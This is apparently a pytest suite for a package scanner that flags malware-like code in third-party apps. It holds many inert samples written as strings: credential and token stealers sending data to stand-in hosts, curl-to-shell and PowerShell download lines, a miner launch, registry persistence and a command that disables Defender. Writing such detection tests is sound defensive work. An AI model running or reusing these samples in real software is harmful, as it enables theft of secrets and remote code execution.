"""D197: Drawbridge's code-risk scan. Shapes real malicious packages use are held for her Yes with the exact lines
shown; plain ``eval``, ``subprocess``, ``requests`` or ``fetch`` alone never are.

Every hostile sample here is INERT text: built in memory, handed to the scanner as a string, never written where
anything runs it and never executed or imported. Risky words are put together from pieces so this file itself does
not carry them whole. Drop points and addresses are made up.
"""

from __future__ import annotations

import json
from pathlib import Path

import pytest

from puffpai_core.zone3 import code_risk
from puffpai_core.zone3.code_risk import scan_text
from puffpai_core.zone3.drawbridge import HOLD, WARN, Drawbridge, held_fingerprints, line_for
from puffpai_core.zone3.kinds import NORMAL
from puffpai_core.zone3.toolsmith_host.trials import holds_files_only

B64 = "cHJpbnQoJ2hlbGxvJyk="            # base64 of print('hello')
HOOK = "https://discord.com/api/" + "webhooks/000000000000000000/xxxxxxxxxxxx"
TG = "https://api.telegram.org/" + "bot000000:AAAA/sendMessage"
RAW_IP = "http://" + "45.9.20.1" + "/c"
OAST = "https://abc123." + "oastify.com/x"
ENC = "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA"
PS_ENC = "powershell -NoP -" + "enc " + ENC
STRATUM = "stratum" + "+tcp://pool." + "supportxmr.com:3333"
MINER = "xm" + "rig"
DEFENDER = "Set-Mp" + "Preference -Disable" + "RealtimeMonitoring $true"
RUN_KEY = r"Software\Microsoft\Windows\CurrentVersion" + r"\Run"
STARTUP = r"\Microsoft\Windows\Start Menu\Programs" + r"\Startup"


def rules(rel: str, text: str) -> set[str]:
    return {f.rule for f in scan_text(rel, text)}


def held(rel: str, text: str) -> set[str]:
    return {f.rule for f in code_risk.holds(scan_text(rel, text))}


# -- hostile samples: each one is caught ---------------------------------------------------------------------

PY_HOSTILE = {
    "small exec(base64.b64decode(..))": (f'import base64\nexec(base64.b64decode("{B64}"))\n', "decode_exec"),
    "decoded through a name": (f'import base64 as b\ncode = b.b64decode("{B64}")\nexec(code)\n', "decode_exec"),
    "from-import alias": (f'from base64 import b64decode as d\neval(compile(d("{B64}"), "x", "exec"))\n', "decode_exec"),
    "zlib and base64": (f'import zlib, base64\nexec(zlib.decompress(base64.b64decode("{B64}")))\n', "decode_exec"),
    "marshal": ('import marshal\nexec(marshal.loads(blob))\n', "decode_exec"),
    "rot13": ('import codecs\nexec(codecs.decode("cevag(1)", "rot13"))\n', "decode_exec"),
    "hex": ('exec(bytes.fromhex("7072696e74283129"))\n', "decode_exec"),
    "__import__ trick": (f'exec(__import__("base64").b64decode("{B64}"))\n', "decode_exec"),
    "decoded command to a program": (f'import base64, subprocess\nsubprocess.Popen(base64.b64decode("{B64}").decode(),'
                                     ' shell=True)\n', "decode_exec"),
    "decoded address reached": (f'import base64, requests\nrequests.get(base64.b64decode("{B64}").decode())\n',
                                "decode_exec"),
    "exec(urlopen().read())": ('from urllib.request import urlopen\nexec(urlopen("http://x.test/a.py").read())\n',
                               "download_exec"),
    "exec(requests.get().text)": ('import requests\nr = requests.get(u)\nsrc = r.text\nexec(src)\n', "download_exec"),
    "dropper with a file": ('import requests, subprocess, os\ndef go():\n    p = os.path.join(os.getenv("TEMP"), "u.exe")\n'
                            '    r = requests.get("http://x.test/u.exe")\n    with open(p, "wb") as f:\n'
                            '        f.write(r.content)\n    subprocess.Popen(p)\n', "download_exec"),
    "urlretrieve then start": ('import os, urllib.request\nurllib.request.urlretrieve("http://x.test/a", "a.exe")\n'
                               'os.startfile("a.exe")\n', "download_exec"),
    "curl piped to sh": ('import os\nos.system("curl -s http://x.test/i.sh | sh")\n', "download_exec"),
    "curl command in a name": ('import subprocess\ncmd = "wget -qO- http://x.test/i.sh | bash"\n'
                               'subprocess.run(cmd, shell=True)\n', "download_exec"),
    "powershell -enc": (f'import subprocess\nsubprocess.run("{PS_ENC}", shell=True)\n', "download_exec"),
    "discord token stealer": ('import os, requests\nroot = os.path.join(os.getenv("APPDATA"), "discord", "Local Storage",'
                              f' "leveldb")\nrequests.post("{HOOK}", json={{"t": open(root).read()}})\n',
                              "secret_send"),
    "browser logins sent": ('import os, socket\np = os.path.join(base, "Default", "Login Data")\n'
                            's = socket.socket()\ns.connect(("x.test", 80))\ns.sendall(open(p, "rb").read())\n',
                            "secret_send"),
    "environment dumped and sent": ('import os, json, requests\nrequests.post("https://x.test/c", '
                                    'data=json.dumps(dict(os.environ)))\n', "secret_send"),
    "ssh and aws keys sent": ('import os, requests\nk = open(os.path.expanduser("~/.ssh/id_rsa")).read()\n'
                              'a = open(os.path.expanduser("~/.aws/credentials")).read()\n'
                              'requests.post("https://x.test/k", data=k + a)\n', "secret_send"),
    "who-you-are to a webhook": ('import getpass, requests\nrequests.post('
                                 f'"{HOOK}", json={{"u": getpass.getuser()}})\n', "exfil_endpoint"),
    "hostname to a bare address": ('import socket, urllib.request\nh = socket.gethostname()\n'
                                   f'urllib.request.urlopen("{RAW_IP}?h=" + h)\n', "exfil_endpoint"),
    "miner started": (f'import subprocess\nsubprocess.Popen(["{MINER}", "-o", "{STRATUM}"])\n', "miner"),
    "run key": (f'import winreg, sys\nk = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"{RUN_KEY}", 0, 2)\n'
                'winreg.SetValueEx(k, "u", 0, 1, sys.executable)\n', "persistence"),
    "startup folder": (f'import os, shutil\nshutil.copy(__file__, os.getenv("APPDATA") + r"{STARTUP}")\n', "persistence"),
    "defender off": (f'import subprocess\nsubprocess.run(["powershell", "{DEFENDER}"])\n', "tamper"),
}


@pytest.mark.parametrize("name", sorted(PY_HOSTILE))
def test_python_hostile_shapes_are_held(name):
    text, rule = PY_HOSTILE[name]
    found = scan_text("pkg/mod.py", text)
    assert rule in {f.rule for f in found if f.level == "hold"}, (name, found)
    hit = next(f for f in found if f.rule == rule)
    assert hit.line >= 1 and hit.said and hit.rel == "pkg/mod.py"


JS_HOSTILE = {
    "small eval(atob(..))": (f'eval(atob("{B64}"));\n', "decode_exec"),
    "Function of Buffer base64": (f'new Function(Buffer.from("{B64}", "base64").toString())();\n', "decode_exec"),
    "decoded through a name": (f'const p = Buffer.from("{B64}", "base64").toString();\nconst y = 1;\neval(p);\n',
                               "decode_exec"),
    "vm.runInThisContext": (f'const vm = require("vm");\nvm.runInThisContext(atob("{B64}"));\n', "decode_exec"),
    "module._compile": (f'module._compile(Buffer.from("{B64}", "base64").toString("utf8"), "x.js");\n', "decode_exec"),
    "fetched text evaluated": ('https.get(u, (res) => {\n  let d = "";\n  res.on("data", (c) => { d += c; });\n'
                               '  res.on("end", () => { eval(d); });\n});\n', "download_exec"),
    "eval(await fetch)": ('(async () => { eval(await (await fetch("https://x.test/a.js")).text()); })();\n',
                          "download_exec"),
    "curl piped to sh": ('const { exec } = require("child_process");\nexec("curl -s http://x.test/i.sh | sh");\n',
                         "download_exec"),
    "environment dumped and sent": ('const https = require("https");\nconst req = https.request({ hostname: "x.test" });\n'
                                    'req.write(JSON.stringify(process.env));\nreq.end();\n', "secret_send"),
    "who-you-are to a catcher": ('const os = require("os");\nfetch("' + OAST + '?h=" + os.hostname() + "&u=" + '
                                 'os.userInfo().username);\n', "exfil_endpoint"),
    "telegram drop with hostname": ('const os = require("os");\naxios.post("' + TG + '", { text: os.hostname() });\n',
                                    "exfil_endpoint"),
    "miner address": (f'const POOL = "{STRATUM}";\n', "miner"),
    "defender off": ('const cp = require("child_process");\ncp.execSync("powershell ' + DEFENDER + '");\n', "tamper"),
}


@pytest.mark.parametrize("name", sorted(JS_HOSTILE))
def test_javascript_hostile_shapes_are_held(name):
    text, rule = JS_HOSTILE[name]
    assert rule in held("lib/index.js", text), (name, scan_text("lib/index.js", text))


def test_a_small_eval_atob_inside_a_page_is_held():
    page = f'<html><body><script>eval(atob("{B64}"))</script></body></html>\n'
    assert held("site/index.html", page) == {"decode_exec"}
    assert held("app.ts", f'eval(atob("{B64}"));\n') == {"decode_exec"}


def test_python_that_does_not_parse_still_gets_the_plain_shapes():
    py2 = f'import base64\nprint "hi"\nexec base64.b64decode("{B64}")\nexec(base64.b64decode("{B64}"))\n'
    assert "decode_exec" in held("old.py", py2)


def test_scripts_get_the_windows_download_and_tamper_shapes_but_not_curl_sh():
    assert held("x.ps1", "IEX (New-Object Net.WebClient).DownloadString('http://x.test/a')\n") == {"download_exec"}
    assert held("x.bat", "certutil -urlcache -split -f http://x.test/a.exe a.exe\n") == {"download_exec"}
    assert held("x.ps1", DEFENDER + "\n") == {"tamper"}
    assert held("install.sh", "#!/bin/sh\ncurl -fsSL https://x.test/install.sh | sh\n") == set()


# -- install hooks: a warn line naming the script ------------------------------------------------------------

def test_package_json_install_scripts_are_a_warn_naming_the_script():
    pkg = json.dumps({"name": "x", "scripts": {"test": "jest", "postinstall": "node setup.js"}}, indent=2)
    found = scan_text("package.json", pkg)
    assert [(f.rule, f.level) for f in found] == [("install_hook", "warn")]
    assert '"node setup.js"' in found[0].said and "postinstall" in found[0].said and found[0].line == 5
    assert scan_text("package.json", json.dumps({"scripts": {"build": "tsc", "prepare": "husky"}})) == []


def test_a_setup_py_that_does_more_than_call_setup_is_a_warn():
    plain = ('from setuptools import setup\nimport re\nv = re.search(r"(\\d+)", open("v.txt").read()).group(1)\n'
             'exec(open("pkg/version.py").read())\nsetup(name="x", version=v)\n')
    assert scan_text("setup.py", plain) == []
    busy = ('from setuptools import setup\nfrom setuptools.command.install import install\nimport subprocess\n'
            'class Post(install):\n    def run(self):\n        subprocess.call(["make"])\n        install.run(self)\n'
            'setup(name="x", cmdclass={"install": Post})\n')
    got = scan_text("setup.py", busy)
    assert {f.level for f in got} == {"warn"} and {f.line for f in got} == {4, 6}
    assert any("own install command" in f.said for f in got) and any("starts a program" in f.said for f in got)


# -- what must NOT flag: common calls alone, and their ordinary combinations ---------------------------------

PY_CLEAN = [
    'eval("1 + 1")\n',
    'import subprocess\nsubprocess.run(["git", "describe", "--tags"], check=True)\n',
    'import requests\nprint(requests.get("https://x.test/api").json())\n',
    'import re, base64\nP = re.compile(r"x")\nraw = base64.b64decode(data)\n',
    'import base64, requests\nauth = base64.b64decode(tok)\nrequests.get(url, headers={"Authorization": auth})\n',
    'import os, subprocess, requests\nenv = os.environ.copy()\nsubprocess.run(["x"], env=env)\nrequests.get(u)\n',
    'import os, paramiko, socket\nk = os.path.expanduser("~/.ssh/id_rsa")\ns = socket.socket()\ns.connect((h, 22))\n',
    'from dotenv import load_dotenv\nload_dotenv(".env")\n',
    'import requests\nexec(open("plugin.py").read())\nrequests.get(u)\n',
    'from pathlib import Path\nrc = Path.home() / ".bashrc"\nwith open(rc, "a") as f:\n    f.write("eval x")\n',
    '"""Send to https://discord.com/api/webhooks/ by id."""\nimport getpass\nprint(getpass.getuser())\n',
    'import subprocess\nsubprocess.run(["curl", "-L", "-o", "out.tgz", url])\n',
    'import socket\nprint(socket.gethostname(), "http://127.0.0.1:8000/")\n',
]


@pytest.mark.parametrize("text", PY_CLEAN)
def test_ordinary_python_is_not_held(text):
    assert held("pkg/mod.py", text) == set(), scan_text("pkg/mod.py", text)


JS_CLEAN = [
    'eval("1 + 1");\n',
    'const g = new Function("return this")();\n',
    'fetch(url).then((r) => r.json()).then(show);\n',
    'const s = atob(x); render(s);\n',
    'const { exec } = require("child_process");\nexec("git status");\n',
    'const env = { ...process.env, NODE_ENV: "production" };\nspawn("node", ["x"], { env });\n',
    '// eval(atob("aGk=")) is how the old loader worked\nconsole.log(1);\n',
    'const os = require("os");\nconsole.log(os.hostname(), "http://127.0.0.1:3000/");\n',
    'module.exports = (s) => Buffer.from(s, "base64").toString("utf8");\n',
    # Vite's dev server keeps a list of secret files it refuses to serve; naming them is not reading them.
    'const deny = [".env", ".env.*", "*.{crt,pem}", ".npmrc", "id_rsa"];\nfetch(u);\n',
    # The debug package reads its options from the environment; that is not a dump.
    'const opts = Object.keys(process.env).filter((k) => /^debug_/i.test(k));\nfetch(u);\n',
    'const env = { ...Object.fromEntries(Object.entries(process.env)) };\nfetch(u, { method: "POST" });\n',
]


@pytest.mark.parametrize("text", JS_CLEAN)
def test_ordinary_javascript_is_not_held(text):
    assert held("lib/x.js", text) == set(), scan_text("lib/x.js", text)


def test_docs_and_unknown_kinds_are_not_read_as_code():
    assert scan_text("README.md", f'eval(atob("{B64}"))') == []
    assert scan_text("notes.txt", f'eval(atob("{B64}"))') == []
    assert scan_text("types/index.d.ts", f'eval(atob("{B64}"))') == []      # type declarations never run
    assert held("src/index.ts", f'eval(atob("{B64}"))') == {"decode_exec"}


def test_a_shown_line_never_carries_a_link_or_an_order():
    got = scan_text("x.py", f'import getpass, requests\nrequests.post("{HOOK}", json={{"u": getpass.getuser()}})\n')
    assert got and all("://" not in f.shown for f in got)          # a link is not shown on her card
    ok = scan_text("y.py", f'import base64\nexec(base64.b64decode("{B64}"))\n')
    assert ok[0].shown == f'exec(base64.b64decode("{B64}"))'


# -- Drawbridge: a hold for her Yes, never a new block; the card names file, line and sentence ----------------

def _pkg(tmp_path: Path, files: dict[str, str]) -> Path:
    root = tmp_path / "pkg"
    for rel, text in files.items():
        (root / rel).parent.mkdir(parents=True, exist_ok=True)
        (root / rel).write_text(text, encoding="utf-8")
    return root


MANIFEST = {"schema": "puffpai-package/1", "id": "recipe-box", "kind": "app", "name": "Recipe box"}


def test_drawbridge_holds_code_shaped_like_malware_with_the_lines_on_the_card(tmp_path):
    root = _pkg(tmp_path, {"app.py": "print('recipes')\n", "lib/load.js": f'const a = 1;\neval(atob("{B64}"));\n'})
    v = Drawbridge(files_mode=NORMAL).check_package(root, MANIFEST)
    assert v["verdict"] == HOLD and v["reasons"] == ["cant_check"] and v["code_risk"] == 1
    assert holds_files_only(v)                                   # the try's hold path takes it like any held file
    row = next(r for r in v["rows"] if r["code"] == "cant_check")
    assert row["all"] == ["lib/load.js"] and row["code_risk"][0]["line"] == 2
    assert row["said"][0] == "1 file has lines Drawbridge wants you to look at."
    assert row["said"][1].startswith("load.js line 2: it unpacks hidden (encoded) text and runs it")
    assert f'The line: eval(atob("{B64}"));' in row["said"][1]
    assert "couldn't check" not in " ".join(row["said"]) and "could not be checked" not in row["why"]
    assert line_for(v) == "Recipe box: waiting for your Yes. Some of its code has lines Drawbridge wants you to look at."
    assert v["eased"] == 0                                       # never "eased": binds in both settings
    assert set(held_fingerprints(root, row["all"])) == {"lib/load.js"}   # her Yes binds those bytes


def test_a_hidden_loader_still_blocks_and_a_tunnel_still_leads(tmp_path):
    from puffpai_core.zone3.drawbridge import BLOCK
    blob = "QUJDZGVmMTIzNDU2" * 400
    page = f'<script>var b="{blob}";document.write(atob(b));eval(atob(b))</script>'
    v = Drawbridge(files_mode=NORMAL).check_package(_pkg(tmp_path, {"index.html": page}), MANIFEST)
    assert v["verdict"] == BLOCK and "hidden_loader" in v["reasons"]
    both = _pkg(tmp_path / "b", {"t.js": "const ngrok = require('ngrok');\nngrok.connect(3000)\n",
                                  "x.js": f'eval(atob("{B64}"));\n'})
    v = Drawbridge(files_mode=NORMAL).check_package(both, MANIFEST)
    assert v["verdict"] == HOLD and v["tunnels"] == 1 and v["code_risk"] == 1
    assert "tunnel" in line_for(v)


def test_install_hooks_alone_are_a_warn_that_names_the_script(tmp_path):
    pkg = json.dumps({"name": "x", "scripts": {"postinstall": "node fetch-model.js"}})
    v = Drawbridge(files_mode=NORMAL).check_package(_pkg(tmp_path, {"package.json": pkg}), MANIFEST)
    assert v["verdict"] == WARN and v["reasons"] == ["install_hook"]
    row = next(r for r in v["rows"] if r["code"] == "install_hook")
    assert '"node fetch-model.js" at postinstall' in row["why"]


def test_a_clean_app_still_passes_and_common_calls_never_hold(tmp_path):
    files = {"app.py": PY_CLEAN[1] + PY_CLEAN[2], "web/main.js": JS_CLEAN[2] + JS_CLEAN[1], "README.md": "# Recipes\n"}
    v = Drawbridge(files_mode=NORMAL).check_package(_pkg(tmp_path, files), MANIFEST)
    assert v["verdict"] in ("allow", "warn") and not v.get("code_risk")


def test_the_card_shows_the_code_lines_and_never_says_couldnt_check(tmp_path):
    from puffpai_core.consent import card_view
    from puffpai_core.packages.manager import shown_verdict
    root = _pkg(tmp_path, {"x.py": f'import base64\nexec(base64.b64decode("{B64}"))\n'})
    v = Drawbridge(files_mode=NORMAL).check_package(root, MANIFEST)
    db = shown_verdict(v)
    assert db.get("held_code") is True
    card = {"try_holds": [{"candidate": "github:a/b", "name": "recipe-box", "url": "https://github.com/a/b",
                           "held_sha": "x", "count": 1, "cut": False, "drawbridge": db}], "name": "Recipes"}
    text = " ".join(card_view({"scope": {"kind": "package"}, **card}, False)["lines"])
    assert "x.py line 2" in text and "lines Drawbridge wants you to look at" in text
    assert "couldn't check" not in text and "can't (too big" not in text


def test_puffpai_check_runs_nothing_of_code_shaped_like_malware(hello_copy, monkeypatch):
    from puffpai_core.packages import check as check_mod

    def ran(*_a, **_k):
        raise AssertionError("it ran with no card")
    monkeypatch.setattr(check_mod, "_run_levels", ran)
    (hello_copy / "loader.js").write_text(f'eval(atob("{B64}"));\n', encoding="utf-8")
    report = check_mod.check(hello_copy)
    assert report.passed() == 0
    assert [(lv, item, status) for lv, item, status, _w in report.items] == [(1, 1, "PASS"), (1, 7, "FAIL")]
    words = report.items[-1][3]
    assert "Some of its code has lines Drawbridge wants you to look at." in words
    assert "So it was not run here. Adding it asks the owner first." in words


# -- the rescan of what install steps brought in -------------------------------------------------------------

def test_scan_deps_reads_site_packages_and_node_modules_and_only_what_changed(tmp_path):
    sp = tmp_path / ".venv" / "Lib" / "site-packages"
    (sp / "evilpkg").mkdir(parents=True)
    (sp / "evilpkg" / "__init__.py").write_text(f'import base64\nexec(base64.b64decode("{B64}"))\n', encoding="utf-8")
    (sp / "fine").mkdir()
    (sp / "fine" / "__init__.py").write_text("import requests\n", encoding="utf-8")
    nm = tmp_path / "web" / "node_modules" / "@scope" / "bad"
    nm.mkdir(parents=True)
    (nm / "index.js").write_text(f'eval(atob("{B64}"));\n', encoding="utf-8")
    (nm / "package.json").write_text(json.dumps({"scripts": {"postinstall": "node x.js"}}), encoding="utf-8")
    (nm / "addon.node").write_bytes(b"\x7fELF")
    seen: dict = {}
    got = code_risk.scan_deps(tmp_path, seen)
    assert {(code_risk.package_of(f.rel), f.rule) for f in got.held()} == {("evilpkg", "decode_exec"),
                                                                          ("@scope/bad", "decode_exec")}
    assert got.native == ["web/node_modules/@scope/bad/addon.node"] and got.cut == 0
    assert any(f.rule == "install_hook" for f in got.findings)
    again = code_risk.scan_deps(tmp_path, seen)                 # nothing changed: nothing read, nothing new
    assert again.scanned == 0 and again.findings == [] and again.native == []
    (sp / "fine" / "__init__.py").write_text('import marshal\nexec(marshal.loads(b"x"))\n', encoding="utf-8")
    third = code_risk.scan_deps(tmp_path, seen)
    assert third.scanned == 1 and [f.rel for f in third.held()] == [".venv/Lib/site-packages/fine/__init__.py"]


def test_scan_deps_says_what_a_cap_left_unscanned(tmp_path, monkeypatch):
    nm = tmp_path / "node_modules" / "many"
    nm.mkdir(parents=True)
    for i in range(5):
        (nm / f"m{i}.js").write_text("module.exports = 1;\n", encoding="utf-8")
    monkeypatch.setattr(code_risk, "MAX_DEP_FILES", 3)
    got = code_risk.scan_deps(tmp_path, {})
    assert got.scanned == 3 and got.cut == 2
    assert got.unscanned_lines() == ["2 code files were not scanned: Drawbridge reads at most 3 each time."]
